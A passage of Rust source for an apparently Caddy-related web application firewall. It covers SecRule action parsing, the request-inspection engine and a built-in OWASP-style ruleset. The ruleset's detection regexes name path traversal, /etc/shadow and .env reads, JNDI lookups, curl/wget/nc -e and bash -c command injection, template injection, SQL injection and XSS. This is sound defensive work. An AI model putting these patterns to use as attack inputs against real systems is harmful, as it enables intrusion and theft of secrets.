        WafAction::Deny
    };
    let rule = WafRuleConfig {
        id,
        targets,
        pattern,
        case_insensitive,
        negate,
        action: resolved_action,
        status,
        score,
        category,
        msg,
    };
    validate_rule_config(&rule)?;
    Ok(rule)
}

fn split_seclang_actions(actions: &str) -> Result<Vec<String>> {
    let mut out = Vec::new();
    let mut current = String::new();
    let mut in_single = false;
    let mut escaped = false;
    for ch in actions.chars() {
        if escaped {
            current.push(ch);
            escaped = false;
            continue;
        }
        if ch == '\\' && in_single {
            escaped = true;
            current.push(ch);
            continue;
        }
        if ch == '\'' {
            in_single = !in_single;
            current.push(ch);
            continue;
        }
        if ch == ',' && !in_single {
            out.push(std::mem::take(&mut current));
        } else {
            current.push(ch);
        }
    }
    if in_single {
        bail!("unterminated single-quoted string in SecRule actions");
    }
    if !current.is_empty() {
        out.push(current);
    }
    Ok(out)
}

fn unquote_action_value(raw: &str) -> String {
    if raw.len() >= 2 && raw.starts_with('\'') && raw.ends_with('\'') {
        let inner = &raw[1..raw.len() - 1];
        inner.replace("\\'", "'").replace("\\\\", "\\")
    } else {
        raw.to_owned()
    }
}

/// Curated, linear-time, low-false-positive OWASP-inspired built-in ruleset.
pub fn builtin_owasp_rules() -> Vec<WafRuleConfig> {
    use WafTarget::*;
    vec![
        // --- Protocol (920xxx) ---
        WafRuleConfig {
            id: 920_100,
            targets: vec![Uri, Query, Headers, Cookies, UserAgent],
            pattern: r"\x00".to_owned(),
            case_insensitive: false,
            negate: false,
            action: WafAction::Deny,
            status: None,
            score: 5,
            category: Some("protocol".to_owned()),
            msg: "NUL byte detected in request".to_owned(),
        },
        WafRuleConfig {
            id: 920_200,
            targets: vec![Uri, Query],
            pattern: r"%25(?:25|2e|2f|5c|00)".to_owned(),
            case_insensitive: true,
            negate: false,
            action: WafAction::Deny,
            status: None,
            score: 5,
            category: Some("protocol".to_owned()),
            msg: "Double- or triple-encoded evasion sequence detected".to_owned(),
        },
        WafRuleConfig {
            id: 920_300,
            targets: vec![Uri, Query, Headers],
            pattern: r"[\r\n]".to_owned(),
            case_insensitive: false,
            negate: false,
            action: WafAction::Deny,
            status: None,
            score: 5,
            category: Some("protocol".to_owned()),
            msg: "CRLF header splitting detected".to_owned(),
        },
        // --- LFI / Path Traversal (930xxx) ---
        WafRuleConfig {
            id: 930_100,
            targets: vec![Uri, Query, Body],
            pattern: r"(?:^|[/\\])\.\.(?:[/\\;]|$)".to_owned(),
            case_insensitive: false,
            negate: false,
            action: WafAction::Deny,
            status: None,
            score: 5,
            category: Some("lfi".to_owned()),
            msg: "Path traversal sequence detected".to_owned(),
        },
        WafRuleConfig {
            id: 930_110,
            targets: vec![Uri, Query, Body],
            pattern: r"(?:/etc/(?:passwd|shadow|group|hosts|sudoers|ssh/)|/proc/self/(?:environ|cmdline|maps|fd|status))".to_owned(),
            case_insensitive: true,
            negate: false,
            action: WafAction::Deny,
            status: None,
            score: 5,
            category: Some("lfi".to_owned()),
            msg: "Sensitive OS file access attempt".to_owned(),
        },
        WafRuleConfig {
            id: 930_120,
            targets: vec![Uri, Query],
            pattern: r"(?:^|[/\\])(?:\.env(?:\.[a-z0-9._-]+)?|\.git/(?:config|head|index|logs)|\.hg/|\.svn/entries|\.htaccess|\.htpasswd|wp-config\.php)(?:$|[/\\?#&])|\b(?:win|boot)\.ini\b".to_owned(),
            case_insensitive: true,
            negate: false,
            action: WafAction::Deny,
            status: None,
            score: 5,
            category: Some("lfi".to_owned()),
            msg: "Restricted dotfile or config access attempt".to_owned(),
        },
        WafRuleConfig {
            id: 930_130,
            targets: vec![Uri, Query, Body],
            pattern: r"\b(?:php|file|expect|phar|zip|gopher|dict)://".to_owned(),
            case_insensitive: true,
            negate: false,
            action: WafAction::Deny,
            status: None,
            score: 5,
            category: Some("lfi".to_owned()),
            msg: "Dangerous stream wrapper URI detected".to_owned(),
        },
        // --- RCE / Injection (932xxx) ---
        WafRuleConfig {
            id: 932_100,
            targets: vec![Uri, Query, Headers, UserAgent, Cookies, Body],
            pattern: r"\$\{(?:jndi|env|sys|java|lower|upper|base64):".to_owned(),
            case_insensitive: true,
            negate: false,
            action: WafAction::Deny,
            status: None,
            score: 5,
            category: Some("rce".to_owned()),
            msg: "Log4Shell / JNDI lookup injection detected".to_owned(),
        },
        WafRuleConfig {
            id: 932_110,
            targets: vec![Uri, Query, Body],
            pattern: r"(?:(?:;|&&|\|\|?)\s*(?:/bin/|/usr/bin/|/usr/local/bin/)(?:sh|bash|dash|zsh|cat|id|whoami|uname|wget|curl|nc|ncat|python[23]?|perl|ruby|php|chmod|chown|rm)\b|(?:;|&&|\|\|)\s*(?:whoami(?:\s|$|[;&|])|uname\s+-[a-z]|rm\s+-[rf]{1,2}\s|chmod\s+[0-7+uogax]{2,}|chown\s+\S|ncat\s+-|nc\s+-[a-z]*e\b|(?:wget|curl)\s+(?:-[a-zA-Z]+\s+)*https?://|(?:bash|sh|dash|zsh)\s+-[ic]\b|python[23]?\s+-c\b|(?:perl|ruby)\s+-e\b|php\s+-r\b|cat\s+/(?:etc|proc|var|tmp|home|root)/)|\|\s*(?:(?:bash|sh|dash|zsh)(?:\s+-[ic]\b|$)|cat\s+/(?:etc|proc|var|tmp|home|root)/|(?:wget|curl)\s+(?:-[a-zA-Z]+\s+)*https?://|whoami(?:\s|$|[;&|])|uname\s+-[a-z]|rm\s+-[rf]{1,2}\s|nc\s+-[a-z]*e\b)|\$\(\s*(?:/bin/|/usr/bin/)?(?:whoami|uname|id\s*\)|(?:cat|wget|curl|sh|bash)\s+[^)\s])|`\s*(?:/bin/|/usr/bin/)?(?:whoami|uname(?:\s+-[a-z]+)?|id|cat\s+/(?:etc|proc)/)\s*`)".to_owned(),
            case_insensitive: true,
            negate: false,
            action: WafAction::Deny,
            status: None,
            score: 5,
            category: Some("rce".to_owned()),
            msg: "OS command injection detected".to_owned(),
        },
        WafRuleConfig {
            id: 932_120,
            targets: vec![Query, Body],
            pattern: r"(?:\{\{\s*(?:\d+\s*\*\s*\d+|config\b|self\b|request\b|lipsum\b|cycler\b|joiner\b|namespace\b|__class__|__mro__|__subclasses__|__globals__)|<%=?\s*(?:system|exec|eval|require|IO\.))".to_owned(),
            case_insensitive: true,
            negate: false,
            action: WafAction::Deny,
            status: None,
            score: 5,
            category: Some("rce".to_owned()),
            msg: "Server-Side Template Injection detected".to_owned(),
        },
        WafRuleConfig {
            id: 932_130,
            targets: vec![Headers, UserAgent, Cookies, Query],
            pattern: r"\(\)\s*\{\s*[^}]*;\s*\}\s*;".to_owned(),
            case_insensitive: false,
            negate: false,
            action: WafAction::Deny,
            status: None,
            score: 5,
            category: Some("rce".to_owned()),
            msg: "Shellshock function definition detected".to_owned(),
        },
        // --- SQL Injection (942xxx) ---
        WafRuleConfig {
            id: 942_100,
            targets: vec![Uri, Query, Cookies, Body],
            pattern: r"\bunion\b(?:\s+all)?\s+\bselect\b".to_owned(),
            case_insensitive: true,
            negate: false,
            action: WafAction::Deny,
            status: None,
            score: 5,
            category: Some("sqli".to_owned()),
            msg: "SQL UNION SELECT injection detected".to_owned(),
        },
        WafRuleConfig {
            id: 942_110,
            targets: vec![Query, Cookies, Body],
            pattern: r"(?:['\x22]\s*(?:or|and)\s+(?:'?\d+'?\s*=\s*'?\d+'?|'[^']{1,32}'\s*=\s*'[^']{1,32}'|true\s*(?:--|/\*|#|;|$))|\bor\s+1\s*=\s*1\b)".to_owned(),
            case_insensitive: true,
            negate: false,
            action: WafAction::Deny,
            status: None,
            score: 5,
            category: Some("sqli".to_owned()),
            msg: "SQL boolean tautology injection detected".to_owned(),
        },
        WafRuleConfig {
            id: 942_120,
            targets: vec![Uri, Query, Cookies, Body],
            pattern: r"\b(?:sleep|benchmark|pg_sleep)\s*\(|\bwaitfor\s+delay\b|\bdbms_pipe\.receive_message\b".to_owned(),
            case_insensitive: true,
            negate: false,
            action: WafAction::Deny,
            status: None,
            score: 5,
            category: Some("sqli".to_owned()),
            msg: "Time-based SQL injection function detected".to_owned(),
        },
        WafRuleConfig {
            id: 942_130,
            targets: vec![Uri, Query, Cookies, Body],
            pattern: r"\binformation_schema\b|\bsys\.tables\b|;\s*(?:drop|truncate|alter)\s+(?:table|database|schema)\b".to_owned(),
            case_insensitive: true,
            negate: false,
            action: WafAction::Deny,
            status: None,
            score: 5,
            category: Some("sqli".to_owned()),
            msg: "SQL schema enumeration or destructive DDL detected".to_owned(),
        },
        WafRuleConfig {
            id: 942_140,
            targets: vec![Query, Cookies],
            pattern: r"['\x22]\s*(?:--|/\*)".to_owned(),
            case_insensitive: false,
            negate: false,
            action: WafAction::Deny,
            status: None,
            score: 4,
            category: Some("sqli".to_owned()),
            msg: "SQL comment-terminated quote injection detected".to_owned(),
        },
        // --- XSS (941xxx) ---
        WafRuleConfig {
            id: 941_100,
            targets: vec![Uri, Query, Cookies, Body],
            pattern: r"<\s*/?\s*script\b".to_owned(),
            case_insensitive: true,
            negate: false,
            action: WafAction::Deny,
            status: None,
            score: 5,
            category: Some("xss".to_owned()),
            msg: "XSS <script> tag detected".to_owned(),
        },
        WafRuleConfig {
            id: 941_110,
            targets: vec![Uri, Query, Cookies, Body],
            pattern: r"\b(?:javascript|vbscript):(?:[^\s+]|(?:\s|\+)*(?:alert|prompt|confirm|eval|Function|void|document|window|location|fetch|import|setTimeout|setInterval)\s*[.(])".to_owned(),
            case_insensitive: true,
            negate: false,
            action: WafAction::Deny,
            status: None,
            score: 5,
            category: Some("xss".to_owned()),
            msg: "XSS javascript:/vbscript: URI scheme detected".to_owned(),
        },
        WafRuleConfig {
            id: 941_120,
            targets: vec![Uri, Query, Cookies, Body],
            pattern: r"<[^>]*[\s/]on(?:error|load|click|mouseover|focus|blur|submit|change|input|keydown|keyup|toggle|animationstart)\s*=".to_owned(),
            case_insensitive: true,
            negate: false,
            action: WafAction::Deny,
            status: None,
            score: 5,
            category: Some("xss".to_owned()),
            msg: "XSS inline DOM event handler detected".to_owned(),
        },
        WafRuleConfig {
            id: 941_130,
            targets: vec![Uri, Query, Body],
            pattern: r"<\s*(?:iframe|object|embed|applet)\b|<\s*(?:svg|img)[^>]*(?:\s|/)on[a-z]+\s*=".to_owned(),
            case_insensitive: true,
            negate: false,
            action: WafAction::Deny,
            status: None,
            score: 5,
            category: Some("xss".to_owned()),
            msg: "XSS dangerous HTML element detected".to_owned(),
        },
        WafRuleConfig {
            id: 941_140,
            targets: vec![Query, Body],
            pattern: r"\bdocument\s*\.\s*(?:cookie|domain|write)\b|\bwindow\s*\.\s*location\b".to_owned(),
            case_insensitive: true,
            negate: false,
            action: WafAction::Deny,
            status: None,
            score: 4,
            category: Some("xss".to_owned()),
            msg: "XSS DOM exfiltration primitive detected".to_owned(),
        },
        // --- Scanners (913xxx) ---
        WafRuleConfig {
            id: 913_100,
            targets: vec![UserAgent],
            pattern: r"\b(?:sqlmap|nikto|nessus|acunetix|nuclei|masscan|zgrab|wpscan|dirbuster|gobuster|ffuf|feroxbuster|havij|netsparker|appscan|openvas|arachni|w3af|burpsuite)\b".to_owned(),
            case_insensitive: true,
            negate: false,
            action: WafAction::Deny,
            status: None,
            score: 5,
            category: Some("scanner".to_owned()),
            msg: "Known security scanner User-Agent detected".to_owned(),
        },
    ]
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct WafMatch {
    pub id: u32,
    pub category: String,
    pub score: u32,
    pub msg: String,
}

#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct WafDecision {
    pub blocked: bool,
    pub detected: bool,
    pub passed: bool,
    pub status: u16,
    pub total_score: u32,
    pub matched_rules: Vec<WafMatch>,
    body_is_form_urlencoded: bool,
}

impl WafDecision {
    fn allow(default_status: u16) -> Self {
        Self {
            blocked: false,
            detected: false,
            passed: false,
            status: default_status,
            total_score: 0,
            matched_rules: Vec::new(),
            body_is_form_urlencoded: false,
        }
    }
}

#[derive(Debug)]
struct CompiledRule {
    id: u32,
    action: WafAction,
    status: Option<u16>,
    score: u32,
    category: String,
    msg: String,
}

#[derive(Debug, Default)]
struct TargetMatcher {
    positive_set: Option<RegexSet>,
    positive_rule_indices: Vec<usize>,
    raw_only_set: Option<RegexSet>,
    raw_only_rule_indices: Vec<usize>,
    negated_rules: Vec<(Regex, usize)>,
    has_pass: bool,
}

impl TargetMatcher {
    fn is_empty(&self) -> bool {
        self.positive_set.is_none() && self.raw_only_set.is_none() && self.negated_rules.is_empty()
    }
}

/// Returns `true` if `path` (raw or after up to 4 percent-decoding passes) contains NUL bytes,
/// backslashes, or dot-segment traversal (`..` / `..;`) that must never bypass WAF via
/// `exclude_paths`.
fn path_has_unsafe_exclusion_chars(path: &str) -> bool {
    fn has_unsafe_raw(s: &str) -> bool {
        if s.contains('\0') || s.contains('\\') {
            return true;
        }
        s.split('/')
            .any(|seg| seg == ".." || seg.starts_with("..;"))
    }

    if has_unsafe_raw(path) {
        return true;
    }
    if !path.contains('%') {
        return false;
    }
    let mut current = path.to_owned();
    for _ in 0..4 {
        let decoded = percent_encoding::percent_decode_str(&current)
            .decode_utf8_lossy()
            .into_owned();
        if has_unsafe_raw(&decoded) {
            return true;
        }
        if decoded == current || !decoded.contains('%') {
            break;
        }
        current = decoded;
    }
    false
}

#[derive(Debug)]
enum PathExclusion {
    Exact(String),
    Prefix(String),
}

impl PathExclusion {
    fn parse(raw: &str) -> Self {
        if let Some(prefix) = raw.strip_suffix('*') {
            Self::Prefix(prefix.to_owned())
        } else if raw.ends_with('/') && raw.len() > 1 {
            Self::Prefix(raw.to_owned())
        } else {
            Self::Exact(raw.to_owned())
        }
    }

    #[inline]
    fn matches(&self, path: &str) -> bool {
        match self {
            Self::Exact(exact) => path == exact,
            Self::Prefix(prefix) => {
                path.starts_with(prefix)
                    || (prefix.ends_with('/') && path == &prefix[..prefix.len() - 1])
            }
        }
    }
}

/// Linear-time, ReDoS-proof compiled WAF engine using per-target `regex::RegexSet` DFAs.
#[derive(Debug)]
pub struct WafEngine {
    mode: WafMode,
    anomaly_threshold: u32,
    status: u16,
    inspect_body: bool,
    max_body_bytes: usize,
    body_limit_action: WafBodyLimitAction,
    exclude_paths: Vec<PathExclusion>,
    exclude_ips: Option<IpSet>,
    rules: Vec<CompiledRule>,
    has_pass_rules: bool,
    targets: [TargetMatcher; WafTarget::STATIC_COUNT],
    header_targets: Vec<(HeaderName, TargetMatcher)>,
}

impl WafEngine {
    /// Compiles a [`WafConfig`] into an immutable, lock-free [`WafEngine`].
    pub fn compile(config: &WafConfig) -> Result<Self> {
        Self::compile_with_base(config, None)
    }

    /// Compiles a [`WafConfig`], resolving any relative `rules_files` against `base_dir`.
    pub fn compile_with_base(config: &WafConfig, base_dir: Option<&Path>) -> Result<Self> {
        let mut effective = config.clone();
        let resolve_path = |raw: &Path| -> PathBuf {
            if raw.is_relative() {
                if let Some(base) = base_dir {
                    base.join(raw)
                } else {
                    raw.to_path_buf()
                }
            } else {
                raw.to_path_buf()
            }
        };
        let included_canon: HashSet<PathBuf> = effective
            .included_files
            .0
            .iter()
            .map(|p| {
                let resolved = resolve_path(p);
                resolved.canonicalize().unwrap_or(resolved)
            })
            .collect();

        // Load any external SecLang rules_files into a dedicated base config so they cannot
        // overwrite explicit caller settings in `effective`.
        let initial_files = std::mem::take(&mut effective.rules_files);
        let mut files_cfg = WafConfig::default();
        let mut active_includes = HashSet::new();
        for raw_file in initial_files {
            let path = resolve_path(&raw_file);
            let canon = path.canonicalize().unwrap_or_else(|_| path.clone());
            if included_canon.contains(&canon) {
                continue;
            }
            if !active_includes.insert(canon.clone()) {
                continue;
            }
            let content = match read_rules_file_bounded(&path) {
                Ok(content) => content,
                Err(err) => {
                    active_includes.remove(&canon);
                    return Err(err);
                }
            };
            let res = parse_seclang_inner(
                &content,
                path.parent(),
                &mut files_cfg,
                0,
                &mut active_includes,
            );
            active_includes.remove(&canon);
            res.with_context(|| format!("in WAF rules file {}", path.display()))?;
        }

        // Apply scalar directives from external rules_files only when the caller did not
        // explicitly override them (via Caddyfile, JSON, or inline SecLang directives).
        if files_cfg.explicit_overrides.mode
            && !effective.explicit_overrides.mode
            && effective.mode == WafMode::On
        {
            effective.mode = files_cfg.mode;
        }
        if files_cfg.explicit_overrides.inspect_body
            && !effective.explicit_overrides.inspect_body
            && !effective.inspect_body
        {
            effective.inspect_body = files_cfg.inspect_body;
        }
        if files_cfg.explicit_overrides.max_body_bytes
            && !effective.explicit_overrides.max_body_bytes
            && effective.max_body_bytes == DEFAULT_MAX_BODY_BYTES
        {
            effective.max_body_bytes = files_cfg.max_body_bytes;
        }
        if files_cfg.explicit_overrides.body_limit_action
            && !effective.explicit_overrides.body_limit_action
            && effective.body_limit_action == WafBodyLimitAction::default()
        {
            effective.body_limit_action = files_cfg.body_limit_action;
        }
        if !files_cfg.exclude_rules.is_empty() {
            effective.exclude_rules.extend(files_cfg.exclude_rules);
            effective.exclude_rules.sort_unstable();
            effective.exclude_rules.dedup();
        }

        let exclude_ips = if effective.exclude_ips.is_empty() {
            None
        } else {
            Some(IpSet::from_specs(&effective.exclude_ips).context("invalid waf exclude_ips")?)
        };
        let exclude_paths: Vec<PathExclusion> = effective
            .exclude_paths
            .iter()
            .map(|p| PathExclusion::parse(p))
            .collect();
        let excluded_ids: BTreeSet<u32> = effective.exclude_rules.iter().copied().collect();
        let excluded_cats: HashSet<String> = effective
            .exclude_categories
            .iter()
            .map(|c| c.to_ascii_lowercase())
            .collect();

        // Merge rules in precedence order (OWASP preset -> external rules_files -> inline rules),
        // deduplicating/overriding by rule ID (last one wins).
        let mut all_rules: Vec<WafRuleConfig> = Vec::new();
        let mut id_to_pos: HashMap<u32, usize> = HashMap::new();
        let mut add_rule = |rule: WafRuleConfig| {
            if let Some(&pos) = id_to_pos.get(&rule.id) {
                all_rules[pos] = rule;
            } else {
                let pos = all_rules.len();
                id_to_pos.insert(rule.id, pos);
                all_rules.push(rule);
            }
        };
        if effective.preset_owasp {
            for rule in builtin_owasp_rules() {
                add_rule(rule);
            }
        }
        for rule in files_cfg.rules {
            add_rule(rule);
        }
        for rule in effective.rules {
            add_rule(rule);
        }

        let mut compiled_rules = Vec::with_capacity(all_rules.len());
        let mut has_pass_rules = false;
        let mut pos_patterns: [Vec<String>; WafTarget::STATIC_COUNT] = Default::default();
        let mut pos_indices: [Vec<usize>; WafTarget::STATIC_COUNT] = Default::default();
        let mut raw_only_patterns: [Vec<String>; WafTarget::STATIC_COUNT] = Default::default();
        let mut raw_only_indices: [Vec<usize>; WafTarget::STATIC_COUNT] = Default::default();
        let mut neg_rules: [Vec<(Regex, usize)>; WafTarget::STATIC_COUNT] = Default::default();
        let mut target_has_pass = [false; WafTarget::STATIC_COUNT];

        type HeaderAcc = (Vec<String>, Vec<usize>, Vec<(Regex, usize)>, bool);
        let mut header_acc: BTreeMap<String, HeaderAcc> = BTreeMap::new();

        for rule in all_rules {
            if excluded_ids.contains(&rule.id) {
                continue;
            }
            let cat = rule
                .category
                .as_deref()
                .unwrap_or("custom")
                .to_ascii_lowercase();
            if excluded_cats.contains(&cat) {
                continue;
            }
            validate_rule_config(&rule)?;
            let is_pass = rule.action == WafAction::Pass;
            if is_pass {
                has_pass_rules = true;
            }
            // Built-in CRLF rule 920_300 must inspect raw URI/Query only (never percent-decoded
            // `%0A` newlines such as legitimate GraphQL-over-GET queries).
            let raw_only_uri_query = rule.id == 920_300 && !rule.negate;
            let rule_idx = compiled_rules.len();
            let eff_pat =
                build_effective_pattern(&rule.pattern, rule.case_insensitive).into_owned();
            compiled_rules.push(CompiledRule {
                id: rule.id,
                action: rule.action,
                status: rule.status,
                score: rule.score,
                category: cat,
                msg: if rule.msg.is_empty() {
                    format!("WAF rule {} matched", rule.id)
                } else {
                    rule.msg
                },
            });
            for target in rule.targets {
                if let Some(tidx) = target.static_index() {
                    if is_pass {
                        target_has_pass[tidx] = true;
                    }
                    if rule.negate {
                        let re = RegexBuilder::new(&eff_pat)
                            .size_limit(REGEX_SIZE_LIMIT)
                            .dfa_size_limit(REGEX_DFA_SIZE_LIMIT)
                            .build()
                            .with_context(|| {
                                format!("failed to compile negated waf rule {}", rule.id)
                            })?;
                        neg_rules[tidx].push((re, rule_idx));
                    } else if raw_only_uri_query
                        && matches!(target, WafTarget::Uri | WafTarget::Query)
                    {
                        raw_only_patterns[tidx].push(eff_pat.clone());
                        raw_only_indices[tidx].push(rule_idx);
                    } else {
                        pos_patterns[tidx].push(eff_pat.clone());
                        pos_indices[tidx].push(rule_idx);
                    }
                } else if let WafTarget::Header(hdr_name) = target {
                    let lower = hdr_name.to_ascii_lowercase();
                    let entry = header_acc.entry(lower).or_default();
                    if is_pass {
                        entry.3 = true;
                    }
                    if rule.negate {
                        let re = RegexBuilder::new(&eff_pat)
                            .size_limit(REGEX_SIZE_LIMIT)
                            .dfa_size_limit(REGEX_DFA_SIZE_LIMIT)
                            .build()
                            .with_context(|| {
                                format!("failed to compile negated waf rule {}", rule.id)
                            })?;
                        entry.2.push((re, rule_idx));
                    } else {
                        entry.0.push(eff_pat.clone());
                        entry.1.push(rule_idx);
                    }
                }
            }
        }

        let mut targets: [TargetMatcher; WafTarget::STATIC_COUNT] = Default::default();
        for tidx in 0..WafTarget::STATIC_COUNT {
            let positive_set = if pos_patterns[tidx].is_empty() {
                None
            } else {
                Some(
                    RegexSetBuilder::new(&pos_patterns[tidx])
                        .size_limit(REGEX_SIZE_LIMIT)
                        .dfa_size_limit(REGEX_DFA_SIZE_LIMIT)
                        .build()
                        .context("failed to compile WAF target RegexSet")?,
                )
            };
            let raw_only_set = if raw_only_patterns[tidx].is_empty() {
                None
            } else {
                Some(
                    RegexSetBuilder::new(&raw_only_patterns[tidx])
                        .size_limit(REGEX_SIZE_LIMIT)
                        .dfa_size_limit(REGEX_DFA_SIZE_LIMIT)
                        .build()
                        .context("failed to compile WAF raw-only target RegexSet")?,
                )
            };
            targets[tidx] = TargetMatcher {
                positive_set,
                positive_rule_indices: std::mem::take(&mut pos_indices[tidx]),
                raw_only_set,
                raw_only_rule_indices: std::mem::take(&mut raw_only_indices[tidx]),
                negated_rules: std::mem::take(&mut neg_rules[tidx]),
                has_pass: target_has_pass[tidx],
            };
        }

        let mut header_targets = Vec::with_capacity(header_acc.len());
        for (hdr_lower, (pats, indices, negs, hdr_has_pass)) in header_acc {
            let header_name = HeaderName::from_bytes(hdr_lower.as_bytes())
                .with_context(|| format!("invalid header target {hdr_lower:?}"))?;
            let positive_set = if pats.is_empty() {
                None
            } else {
                Some(
                    RegexSetBuilder::new(&pats)
                        .size_limit(REGEX_SIZE_LIMIT)
                        .dfa_size_limit(REGEX_DFA_SIZE_LIMIT)
                        .build()
                        .with_context(|| {
                            format!("failed to compile WAF header RegexSet for {hdr_lower:?}")
                        })?,
                )
            };
            header_targets.push((
                header_name,
                TargetMatcher {
                    positive_set,
                    positive_rule_indices: indices,
                    raw_only_set: None,
                    raw_only_rule_indices: Vec::new(),
                    negated_rules: negs,
                    has_pass: hdr_has_pass,
                },
            ));
        }

        Ok(Self {
            mode: effective.mode,
            anomaly_threshold: effective.anomaly_threshold.max(1),
            status: effective.status,
            inspect_body: effective.inspect_body,
            max_body_bytes: effective.max_body_bytes.max(1),
            body_limit_action: effective.body_limit_action,
            exclude_paths,
            exclude_ips,
            rules: compiled_rules,
            has_pass_rules,
            targets,
            header_targets,
        })
    }

    #[inline]
    pub fn is_enabled(&self) -> bool {
        self.mode != WafMode::Off && !self.rules.is_empty()
    }

    #[inline]
    pub fn mode(&self) -> WafMode {
        self.mode
    }

    #[inline]
    pub fn inspect_body_enabled(&self) -> bool {
        self.inspect_body
    }

    /// Returns `true` when body inspection is enabled and at least one compiled Phase 2
    /// (`WafTarget::Body`) rule has `action == WafAction::Pass`.
    #[inline]
    pub fn has_phase2_pass_rules(&self) -> bool {
        self.inspect_body && self.static_matcher(&WafTarget::Body).has_pass
    }

    #[inline]
    pub fn max_body_bytes(&self) -> usize {
        self.max_body_bytes
    }

    #[inline]
    pub fn body_limit_action(&self) -> WafBodyLimitAction {
        self.body_limit_action
    }

    #[inline]
    pub fn is_excluded(&self, path: &str, client_ip: Option<IpAddr>) -> bool {
        if let Some(ip) = client_ip
            && let Some(set) = &self.exclude_ips
            && set.contains(ip)
        {
            return true;
        }
        if self.exclude_paths.is_empty() || path_has_unsafe_exclusion_chars(path) {
            return false;
        }
        self.exclude_paths.iter().any(|excl| excl.matches(path))
    }

    /// Returns `true` only when body inspection is enabled, the request is not excluded,
    /// has a body-bearing HTTP method, is NOT a WebSocket upgrade (`GET` is already excluded),
    /// and either has an inspectable text/JSON/form/XML/multipart `Content-Type` or omits
    /// `Content-Type` on a body-bearing `POST`/`PUT`/`PATCH` request.
    pub fn should_inspect_body(
        &self,
        method: &Method,
        headers: &HeaderMap,
        path: &str,
        client_ip: Option<IpAddr>,
    ) -> bool {
        if !self.is_enabled() || !self.inspect_body {
            return false;
        }
        if self.static_matcher(&WafTarget::Body).is_empty() {
            return false;
        }
        // WebSocket upgrades (RFC 6455) always use GET and are excluded here; arbitrary `Upgrade`
        // headers on POST/PUT/PATCH must NOT bypass Phase 2 WAF body inspection.
        if matches!(
            *method,
            Method::GET | Method::HEAD | Method::OPTIONS | Method::TRACE | Method::CONNECT
        ) {
            return false;
        }
        if self.is_excluded(path, client_ip) {
            return false;
        }
        let mut saw_nonempty_content_type = false;
        for ct_val in headers.get_all(header::CONTENT_TYPE) {
            let Ok(ct_str) = ct_val.to_str() else {
                // Fail-closed on non-ASCII/malformed Content-Type headers.
                return true;
            };
            for part in ct_str.split(',') {
                let mime = part
                    .split(';')
                    .next()
                    .unwrap_or("")
                    .trim()
                    .to_ascii_lowercase();
                if !mime.is_empty() {
                    saw_nonempty_content_type = true;
                }
                if is_inspectable_content_type(&mime) {
                    return true;
                }
            }
        }
        if !saw_nonempty_content_type {
            let has_nonempty_body = headers.contains_key(header::TRANSFER_ENCODING)
                || headers
                    .get(header::CONTENT_LENGTH)
                    .and_then(|v| v.to_str().ok())
                    .and_then(|s| s.trim().parse::<usize>().ok())
                    .is_none_or(|len| len > 0);
            if matches!(*method, Method::POST | Method::PUT | Method::PATCH) {
                return has_nonempty_body;
            }
            return headers.contains_key(header::TRANSFER_ENCODING)
                || headers
                    .get(header::CONTENT_LENGTH)
                    .and_then(|v| v.to_str().ok())
                    .and_then(|s| s.trim().parse::<usize>().ok())
                    .is_some_and(|len| len > 0);
        }
        false
    }

    #[inline]
    fn static_matcher(&self, target: &WafTarget) -> &TargetMatcher {
        &self.targets[target.static_index().expect("static WafTarget")]
    }

    /// Phase 1 inspection: URI, query string, HTTP method, headers, cookies, and User-Agent.
    pub fn inspect_request(
        &self,
        method: &str,
        path: &str,
        query: Option<&str>,
        headers: &HeaderMap,
        client_ip: Option<IpAddr>,
    ) -> WafDecision {
        let mut decision = WafDecision::allow(self.status);
        decision.body_is_form_urlencoded = headers_are_form_urlencoded(headers);
        if !self.is_enabled() || self.is_excluded(path, client_ip) {
            return decision;
        }

        // Method
        let method_matcher = self.static_matcher(&WafTarget::Method);
        if self.eval_matcher(method_matcher, method, &mut decision) {
            return decision;
        }

        // URI (raw-only CRLF rules + raw positive rules when percent-encoded + decoded full eval)
        let uri_matcher = self.static_matcher(&WafTarget::Uri);
        if !uri_matcher.is_empty() {
            if self.eval_raw_only(uri_matcher, path, &mut decision) {
                return decision;
            }
            if path.contains('%') && self.eval_positive_only(uri_matcher, path, &mut decision) {
                return decision;
            }
            let decoded = normalize_percent_decoded(path, false);
            if self.eval_matcher(uri_matcher, &decoded, &mut decision) {
                return decision;
            }
        }

        // Query string
        let query_matcher = self.static_matcher(&WafTarget::Query);
        if !query_matcher.is_empty() {
            if let Some(q) = query
                && !q.is_empty()
            {
                if self.eval_raw_only(query_matcher, q, &mut decision) {
                    return decision;
                }
                if (q.contains('%') || q.contains('+'))
                    && self.eval_positive_only(query_matcher, q, &mut decision)
                {
                    return decision;
                }
                let decoded = normalize_percent_decoded(q, true);
                if self.eval_matcher(query_matcher, &decoded, &mut decision) {
                    return decision;
                }
            } else if !query_matcher.negated_rules.is_empty()
                && self.eval_negated_only(query_matcher, "", &mut decision)
            {
                return decision;
            }
        }

        // User-Agent
        let ua_matcher = self.static_matcher(&WafTarget::UserAgent);
        if !ua_matcher.is_empty()
            && self.eval_header_values(
                ua_matcher,
                headers.get_all(header::USER_AGENT),
                false,
                &mut decision,
            )
        {
            return decision;
        }

        // Specific per-header targets (REQUEST_HEADERS:<Name>)
        for (hdr_name, matcher) in &self.header_targets {
            if self.eval_header_values(matcher, headers.get_all(hdr_name), false, &mut decision) {
                return decision;
            }
        }

        // Cookies (percent-decoded WITHOUT turning '+' into space, preserving base64 cookie values)
        let cookie_matcher = self.static_matcher(&WafTarget::Cookies);
        if !cookie_matcher.is_empty()
            && self.eval_header_values(
                cookie_matcher,
                headers.get_all(header::COOKIE),
                true,
                &mut decision,
            )
        {
            return decision;
        }

        // All request headers
        let headers_matcher = self.static_matcher(&WafTarget::Headers);
        if !headers_matcher.is_empty() {
            if headers_matcher.negated_rules.is_empty() {
                for (name, val) in headers {
                    let raw = String::from_utf8_lossy(val.as_bytes());
                    let mut line = String::with_capacity(name.as_str().len() + 2 + raw.len());
                    line.push_str(name.as_str());
                    line.push_str(": ");
                    line.push_str(&raw);
                    if self.eval_positive_only(headers_matcher, &line, &mut decision) {
                        return decision;
                    }
                }
            } else {
                let lines: Vec<String> = headers
                    .iter()
                    .map(|(name, val)| {
                        let raw = String::from_utf8_lossy(val.as_bytes());
                        let mut line = String::with_capacity(name.as_str().len() + 2 + raw.len());
                        line.push_str(name.as_str());
                        line.push_str(": ");
                        line.push_str(&raw);
                        line
                    })
                    .collect();
                let refs: Vec<Cow<'_, str>> =
